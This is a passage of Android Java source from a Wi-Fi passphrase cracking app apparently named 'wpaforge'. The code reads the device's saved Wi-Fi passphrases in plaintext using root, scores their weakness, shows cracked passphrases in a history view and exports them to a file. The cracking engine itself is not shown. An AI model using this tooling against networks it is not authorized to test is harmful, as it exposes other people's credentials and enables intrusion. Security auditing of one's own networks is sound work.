            LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
            clp.rightMargin = px(6);
            chips.addView(c, clp);
            savedWifiChips[i] = c;
        }
        d.addView(chips);

        savedWifiListBox = new LinearLayout(this);
        savedWifiListBox.setOrientation(LinearLayout.VERTICAL);
        d.addView(savedWifiListBox);
        renderSavedWifiRows();

        d.addHint(L.f("共 %d 个网络：弱口令 %d、开放 %d。分数越高越容易被猜中；口令只在本机显示。",
                "%d networks: %d weak, %d open. Higher score = easier to guess. Shown locally only.",
                savedWifiChipCounts[0], savedWifiChipCounts[1], savedWifiChipCounts[2]));
        d.setNegative(L.s("关闭", "Close"), null);
        d.show();
    }

    /** 过滤胶囊外观（选中＝实心琥珀）。 */
    private void refreshSavedWifiChips() {
        for (int i = 0; i < savedWifiChips.length; i++) {
            TextView c = savedWifiChips[i];
            if (c == null) continue;
            boolean on = (i == savedWifiFilter);
            c.setTextColor(on ? ON_ACCENT : AmberTheme.TEXT_DIM);
            c.setBackground(on
                    ? io.github.wlmosv_png.wpaforge.ui.UiKit.ripple(ACCENT, dp(AmberTheme.RADIUS_CHIP))
                    : io.github.wlmosv_png.wpaforge.ui.UiKit.rippleStroked(
                            AmberTheme.CARD_2, BTN_2ND_EDGE, dp(AmberTheme.RADIUS_CHIP), dp(0.8f)));
        }
    }

    /** 按当前过滤重建行（**只影响显示**，不动读取与评分）。 */
    private void renderSavedWifiRows() {
        if (savedWifiListBox == null) return;
        savedWifiListBox.removeAllViews();
        int shown = 0;
        for (SavedWifiReader.Saved sw : savedWifiList) {
            boolean keep;
            if (savedWifiFilter == 1) {
                keep = sw.hasPassword() && SavedWifiReader.weaknessScore(sw.password) >= 50;
            } else if (savedWifiFilter == 2) {
                keep = !sw.hasPassword();
            } else {
                keep = true;
            }
            if (!keep) continue;
            savedWifiListBox.addView(savedWifiRow(sw));
            shown++;
        }
        if (shown == 0) {
            savedWifiListBox.addView(AmberTheme.emptyBox(this, dp,
                    L.s("这个筛选下没有网络", "Nothing under this filter"),
                    L.s("点「全部」看完整列表", "Tap All for the full list")));
        }
        refreshSavedWifiChips();
    }

    /**
     * 一行已存网络。
     *
     * <p>口令那行**必须**允许折行：这是这页存在的意义（看清自己在用的口令），
     * 所以刻意不设 singleLine、也不设省略号 —— 长口令最多折三行，绝不变成 `xx…yy`。
     */
    private View savedWifiRow(SavedWifiReader.Saved sw) {
        boolean open = !sw.hasPassword();
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(AmberTheme.rowBg(this, dp, AmberTheme.RADIUS_CARD));
        card.setPadding(px(14), px(12), px(14), px(12));
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.bottomMargin = px(8);
        card.setLayoutParams(clp);

        // 第一行：SSID + 强度胶囊
        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);

        TextView ssid = new TextView(this);
        ssid.setText(sw.ssid);
        ssid.setTextSize(AmberTheme.FS_TITLE);
        ssid.setTextColor(TEXT);
        ssid.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        ssid.setSingleLine(true);
        ssid.setEllipsize(TextUtils.TruncateAt.END);   // 名字可以截断：右边还有胶囊
        head.addView(ssid, new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f));

        int score = open ? -1 : SavedWifiReader.weaknessScore(sw.password);
        TextView chip = new TextView(this);
        chip.setText(open ? L.s("开放网络", "Open") : (SavedWifiReader.weaknessLabel(score) + " " + score));
        chip.setTextSize(AmberTheme.FS_LABEL);
        chip.setTextColor(open ? AmberTheme.TEXT_DIM : savedWifiScoreColor(score));
        chip.setBackground(roundBg(open ? AmberTheme.CARD_3 : savedWifiScoreBg(score),
                AmberTheme.RADIUS_CHIP));
        chip.setPadding(px(8), px(3), px(8), px(3));
        LinearLayout.LayoutParams chlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        chlp.leftMargin = px(8);
        head.addView(chip, chlp);
        card.addView(head);

        // 第二行：口令本体（完整显示，最多折三行）
        TextView pw = new TextView(this);
        if (open) {
            pw.setText(L.s("（开放网络，无口令）", "(open network, no passphrase)"));
            pw.setTextSize(AmberTheme.FS_BODY);
            pw.setTextColor(AmberTheme.TEXT_FAINT);
        } else {
            pw.setText(sw.password);
            pw.setTextSize(AmberTheme.FS_ACTION);
            pw.setTextColor(TEXT);
            pw.setTypeface(Typeface.MONOSPACE);
        }
        pw.setSingleLine(false);      // ← 关键：不截断
        pw.setMaxLines(3);
        pw.setLineSpacing(px(3), 1f);
        pw.setTextIsSelectable(true);
        LinearLayout.LayoutParams plp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        plp.topMargin = px(6);
        card.addView(pw, plp);

        // 第三行：长度 / 安全类型 / 复制提示
        TextView meta = new TextView(this);
        String sec = sw.security == null || sw.security.isEmpty() ? "-" : sw.security;
        meta.setText(open
                ? L.f("安全类型 %s · 无需口令", "Security %s · no passphrase", sec)
                : L.f("长度 %d · 安全类型 %s · 点这一行复制口令",
                        "Length %d · %s · tap to copy", sw.password.length(), sec));
        meta.setTextSize(AmberTheme.FS_LABEL);
        meta.setTextColor(AmberTheme.TEXT_FAINT);
        LinearLayout.LayoutParams mlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        mlp.topMargin = px(4);
        card.addView(meta, mlp);

        if (!open) {
            card.setBackground(io.github.wlmosv_png.wpaforge.ui.UiKit.rippleStroked(
                    AmberTheme.CARD, AmberTheme.EDGE, dp(AmberTheme.RADIUS_CARD), dp(0.8f)));
            card.setOnClickListener(v -> copySavedWifiPassword(sw.ssid, sw.password));
        }
        return card;
    }

    /** 强度分档色（与观测页的信号档位色同风格：越弱越刺眼）。 */
    private int savedWifiScoreColor(int score) {
        if (score >= 70) return DANGER;
        if (score >= 50) return ACCENT;
        if (score >= 30) return AmberTheme.TEXT_DIM;
        return OK_GREEN;
    }

    private int savedWifiScoreBg(int score) {
        if (score >= 70) return AmberTheme.DANGER_SOFT_BG;
        if (score >= 50) return AmberTheme.WARN_BG;
        return AmberTheme.CARD_3;
    }

    /** 点整行复制口令（只写系统剪贴板，不落盘、不上传）。 */
    private void copySavedWifiPassword(String ssid, String pw) {
        try {
            android.content.ClipboardManager cm = (android.content.ClipboardManager)
                    getSystemService(CLIPBOARD_SERVICE);
            if (cm == null) throw new IllegalStateException("no clipboard");
            cm.setPrimaryClip(android.content.ClipData.newPlainText("wifi-passphrase", pw));
            Toast.makeText(this, L.f("已复制「%s」的口令", "Passphrase copied (%s)", ssid),
                    Toast.LENGTH_SHORT).show();
        } catch (Throwable t) {
            Toast.makeText(this, L.s("复制失败: ", "Copy failed: ")
                    + t.getClass().getSimpleName(), Toast.LENGTH_SHORT).show();
        }
    }

    /** 刷新观测页的已存 WiFi 卡片文案 */
    private void updateSavedWifiCard() {
        if (savedWifiCard == null) return;
        if (savedWifiTotal < 0) {
            savedWifiCard.setText(L.s(
                    "点击自查本机已保存的 WiFi 口令\n"
                    + "口令由系统明文保存，需 root 读取。\n"
                    + "只在本机展示，不上传。",
                    "Tap to audit saved Wi-Fi passphrases\n"
                    + "Passphrases are stored in plaintext; root is required.\n"
                    + "Shown locally only, never uploaded."));
            savedWifiCard.setTextColor(TEXT_DIM);
            return;
        }
        if (savedWifiTotal == 0) {
            savedWifiCard.setText(L.s("没有读到已保存的网络。\n点击重试。",
                    "No saved networks found.\nTap to retry."));
            savedWifiCard.setTextColor(TEXT_DIM);
            return;
        }
        boolean bad = savedWifiWeak > 0;
        savedWifiCard.setText(L.f(
                "已保存 %d 个网络，其中 %d 个弱口令\n点击查看明细\n"
                + "口令只在本机展示，不上传。",
                "%d saved networks, %d weak passphrases\nTap for details\n"
                + "Shown locally only, never uploaded.",
                savedWifiTotal, savedWifiWeak));
        savedWifiCard.setTextColor(bad ? DANGER : OK_GREEN);
    }

    private void showSavedWifi() {
        final NetDialog dlg = new NetDialog(this, L.s("本机已存 WiFi", "Saved Wi-Fi"),
                L.s("正在读取系统配置…", "Reading system configuration…"));
        dlg.setNegative(L.s("关闭", "Close"), null);
        dlg.show();

        new Thread(() -> {
            String issue = SavedWifiReader.checkAccess();
            if (!issue.isEmpty()) {
                ui.post(() -> {
                    savedWifiTotal = -2;
                    if (savedWifiCard != null) {
                        savedWifiCard.setText(L.s(
                                "无法读取：需要 root\n点击重试",
                                "Cannot read: root required\nTap to retry"));
                        savedWifiCard.setTextColor(DANGER);
                    }
                });
                ui.post(() -> dlg.dismiss());
                ui.post(() -> NetDialog.info(this, L.s("无法读取", "Cannot read"), issue
                        + "\n\n这项功能需要 root，用来读取系统保存的 WiFi 配置。"));
                return;
            }
            java.util.List<SavedWifiReader.Saved> list = SavedWifiReader.read();
            int weakCount = 0;
            for (SavedWifiReader.Saved sw : list) {
                if (sw.hasPassword() && SavedWifiReader.weaknessScore(sw.password) >= 50) weakCount++;
            }
            final int fWeak = weakCount;
            ui.post(() -> {
                savedWifiTotal = list.size();
                savedWifiWeak = fWeak;
                updateSavedWifiCard();
            });
            ui.post(() -> dlg.dismiss());
            ui.post(() -> {
                if (list.isEmpty()) {
                    NetDialog.info(this, L.s("本机已存 WiFi", "Saved Wi-Fi"), L.s("没有读到任何已保存的网络。", "No saved networks found."));
                    return;
                }
                showSavedWifiList(list);
            });
        }).start();
    }

    // ---------------- 破解记录 ----------------

    private void showHistory() {
        /* 读历史**必须放后台**：`load()` 对每条命中记录都要走一次
         * Android Keystore 解密（用户 107 条命中 → 107 次），在主线程上跑
         * 会明显卡一下。这一页确实需要明文（要显示口令），所以是搬线程而不是免解密。 */
        new Thread(() -> {
            final java.util.List<HistStore.Record> list = HistStore.load(MainActivity.this);
            ui.post(() -> showHistoryDialog(list));
        }, "wpaforge-hist").start();
    }

    private void showHistoryDialog(final java.util.List<HistStore.Record> list) {
        if (list.isEmpty()) {
            NetDialog.info(this, L.s("破解记录", "Crack history"), L.s("还没有记录。跑一次破解就会自动记下来。", "No records yet. One crack run will start recording automatically."));
            return;
        }
        int hits = 0;
        for (HistStore.Record r : list) if (r.hit) hits++;
        NetDialog d = new NetDialog(this, L.s("破解记录", "Crack history"),
                L.s("共 ", "Total ") + list.size() + L.f(" 条，成功 %s 条。", " records, %s succeeded.", hits));
        int show = Math.min(30, list.size());
        for (int i = 0; i < show; i++) {
            HistStore.Record r = list.get(i);
            String line = r.timeLabel() + "  " + r.ssid
                    + (r.hit ? "\n✓ " + r.displayPassphrase()
                             : L.s("\n✗ 未命中", "\n✗ no match"))
                    + L.f("   试了 %d 条 / %s", "   tried %d / %s", r.tested, r.durationLabel());
            d.addItem(line, null);
        }
        if (list.size() > show) d.addHint(L.s("只显示最近 ", "Showing most recent ") + show + L.s(" 条。", " entries."));
        d.setDanger(L.s("清空记录", "Clear records"), dd -> {
            HistStore.clear(this);
            histSummary = null;
            Toast.makeText(this, L.s("已清空", "Cleared"), Toast.LENGTH_SHORT).show();
        });
        d.setNegative(L.s("关闭", "Close"), null);
        d.show();
    }

    private void doExport() {
        new Thread(() -> {
            java.io.File txt = HistStore.exportText(this);
            java.io.File pw = HistStore.exportPasswords(this);
            ui.post(() -> {
                if (txt == null) {
                    NetDialog.info(this, L.s("导出失败", "Export failed"), L.s("没有可导出的记录，或写入失败。", "No records to export, or the write failed."));
                    return;
                }
                NetDialog d = new NetDialog(this, L.s("导出完成", "Export complete"),
                        "记录文件:\n" + txt.getAbsolutePath()
                        + "\n\n成功口令表:\n" + (pw != null ? pw.getAbsolutePath() : "无"));
                d.addHint(L.s("文件在应用私有目录，可用文件管理器访问 ", "Files are in the app's private directory, reachable via a file manager: ")
                        + "Android/data/io.github.wlmosv_png.wpaforge/files/");
                d.setPositive(L.s("知道了", "Got it"), null);
                d.show();
            });
        }).start();
    }

    // ---------------- 权限 ----------------

    /** 刷新权限状态行：逐项列出现在有/没有。 */
    /**
     * 权限状态展示。
     *
     * 启动时已自动申请过，所以这里只做两件事：
     *   1. 告诉用户「齐了」还是「缺什么」
     *   2. 只有确实缺、且系统不会再弹（被永久拒绝）时，
     *      才露出「去系统设置里允许」按钮
     *
     * 齐全时不显示按钮 —— 没缺东西还给个申请入口是纯噪音。
     */
    private void refreshPermLabel() {
        if (permLabel == null) return;
        boolean loc = grantedOrFalse(android.Manifest.permission.ACCESS_FINE_LOCATION);
        boolean near = Build.VERSION.SDK_INT < 33
                || grantedOrFalse("android.permission.NEARBY_WIFI_DEVICES");
        // 定位开关：不在应用权限里，permFixBtn 帮不上忙（系统设置页没有这一项），只在文案里说明。
        boolean locSwitch = scanner == null || scanner.isLocationEnabled();
        boolean allOk = loc && near && locSwitch;

        StringBuilder sb = new StringBuilder();
        sb.append(permLine(android.Manifest.permission.ACCESS_FINE_LOCATION,
                L.s("定位（读取 SSID / 扫描）", "Location (read SSID / scan)")));
        if (Build.VERSION.SDK_INT >= 33) {
            sb.append('\n').append(permLine("android.permission.NEARBY_WIFI_DEVICES",
                    L.s("附近设备（扫描）", "Nearby devices (scan)")));
        }
        // 定位开关是系统级开关，不在应用权限页里，所以单独一行写清楚去哪儿开。
        sb.append('\n');
        sb.append("  ").append(locSwitch ? "✓ " : "✗ ").append(L.s("系统定位开关（必须打开）",
                "System location toggle (must be on)"));
        if (!locSwitch) {
            sb.append(L.s(" —— 关着时扫描结果一定是空的，权限给了也一样。请下拉通知栏打开「定位」（系统设置页里没有这一项）。",
                    " - scans are always empty while it is off, even with permissions granted; turn it on from Quick Settings."));
        }
        sb.append('\n');
        if (allOk) {
            sb.append(L.s("已就绪，无需操作。", "All set — nothing to do."));
        } else {
            sb.append(L.s("缺少上面标 ✗ 的权限，扫描会拿不到数据。\n"
                            + "若点了没反应，说明系统已不再弹窗，请用下方按钮去设置里允许。",
                    "Missing the ✗ items above; scanning will return no data.\n"
                            + "If nothing pops up, the system stopped asking — "
                            + "use the button below to allow it in Settings."));
        }
        permLabel.setText(sb.toString());

        if (permFixBtn != null) {
            permFixBtn.setVisibility(allOk ? View.GONE : View.VISIBLE);
        }
    }

    /** 权限是否已授予；异常一律当未授予 */
    private boolean grantedOrFalse(String perm) {
        try {
            return checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED;
        } catch (Throwable t) {
            return false;
        }
    }

    private String permLine(String perm, String label) {
        boolean ok;
        try {
            ok = checkSelfPermission(perm) == PackageManager.PERMISSION_GRANTED;
        } catch (Throwable t) {
            ok = false;
        }
        return (ok ? "✓ " : "✗ ") + label;
    }

    /** 跳到系统「应用信息」页，手动开权限。 */
    private void openAppSettings() {
        try {
            android.content.Intent i = new android.content.Intent(
                    android.provider.Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            i.setData(android.net.Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Throwable t) {
            Toast.makeText(this, L.s("无法打开系统设置页", "Cannot open app settings"),
                    Toast.LENGTH_SHORT).show();
        }
    }

    private void requestPermsIfNeeded() {
        List<String> need = new ArrayList<>();
        if (Build.VERSION.SDK_INT >= 33) {
            need.add("android.permission.NEARBY_WIFI_DEVICES");
        }
        need.add(Manifest.permission.ACCESS_FINE_LOCATION);
        List<String> ask = new ArrayList<>();
        for (String p : need) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) ask.add(p);
        }
        if (!ask.isEmpty()) {
            if (Build.VERSION.SDK_INT >= 23) {
                requestPermissions(ask.toArray(new String[0]), 1001);
            }
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] results) {
        super.onRequestPermissionsResult(code, perms, results);
        // 权限请求返回后刷新设置页那行状态
        if (code == 1001 || code == 1003) {
            if (permLabel != null) refreshPermLabel();
        }
        if (scanner != null) scanner.emit();
    }

    @Override
    protected void onResume() {
        super.onResume();
        // autojoin 残留恢复：上次若进程被杀 / OOM，可能停在「限制自动重连」
        wpsAutojoinRestore();
        wpsStatsLoad();
        checkBackgroundStall();
        // 回前台：目标/字典的显示与「权威」对齐一次（后台跑过的任务会在这里补回来）
        restoreSelectionFromAuthority();
        refreshQueue();          // 队列可能也是旧的（后台跑完）→ 重读并重画状态行
        if (currentTab == 0) {
            // 从后台回来要把雷达动画接上，否则会停在最后一帧
            if (radar != null) radar.startSpin();
            if (scanner != null) scanner.start();
        }
        // 每次回到前台都复查权限：
        //   1. 用户可能刚从系统设置里把权限打开
        //   2. onCreate 里申请过一次不代表成功（有些 ROM 在前台未就绪时会丢弃请求）
        if (permLabel != null) refreshPermLabel();
        requestPermsIfNeeded();
    }

    @Override
    protected void onPause() {
        super.onPause();
        if (scanner != null) scanner.stop();
        // 停掉动画，避免后台空转耗电
        if (radar != null) radar.stopSpin();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        if (scanner != null) scanner.stop();
        if (engine != null) engine.cancel();
        if (serviceBound) {
            try {
                if (crackService != null) crackService.removeCallback(svcCallback);
                unbindService(svcConn);
            } catch (Exception ignored) {}
            serviceBound = false;
        }
    }
}
